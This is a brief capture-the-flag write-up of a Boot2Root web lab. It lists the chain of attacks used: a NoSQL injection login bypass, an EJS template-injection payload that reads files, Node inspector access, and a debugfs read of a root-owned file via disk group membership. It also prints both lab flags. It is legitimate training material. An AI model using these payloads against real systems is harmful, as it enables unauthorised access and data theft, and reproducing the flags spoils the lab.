# Do Not Disturb

**Category:** Boot2Root / Web
**Date Completed:** 2026-12-23
**Room Link:** [FILL FROM LAB]

## Room Overview

Hacker Holidays 2026 (Day 7) Boot2Root involving a poolside platform, NoSQL injection, SSTI, a Node debugger, and `debugfs`.

## Key Concepts Learned

- MongoDB NoSQL injection authentication bypass
- EJS Server-Side Template Injection (SSTI)
- Node.js inspector/debugger exploitation
- Linux disk group privilege escalation using `debugfs`

## Practical Answers / Notes

- User Flag: `THM{w4rm_s3ss10n_h1j4ck3d}`
- Root Flag: `THM{r4w_d1sk_4cc3ss_w4s_t00_much}`

## 🛠️ Commands & Steps Used

| # | Command / Action | Purpose / Result |
| :-: | :--- | :--- |
| 1 | MongoDB NoSQL injection (`password[$ne]=null`) with `attendant` | Bypassed login and accessed `/staff` panel |
| 2 | EJS SSTI payload: `<%= process.mainModule.require('fs').readFileSync('/home/poolside/user.txt','utf8') %>` | Obtained RCE as `poolside` and read User Flag |
| 3 | Access Node inspector `127.0.0.1:9229` (`lotus-telemetry.service`) | Reached `pipelinesvc` user context |
| 4 | `debugfs -R "cat /root/root.txt" /dev/nvme0n1p1` | Bypassed filesystem permissions via `disk` group and read Root Flag |

## Tools Used

- Web browser
- NoSQL injection client
- EJS SSTI payload
- Node.js debugger
- debugfs

## SOC Analyst Perspective (Key Takeaways)

Shows how NoSQL injection and template injection lead to RCE, and why granting `disk` group access exposes raw block devices; SOC should monitor suspicious login bypasses, template errors, and debugger port access.
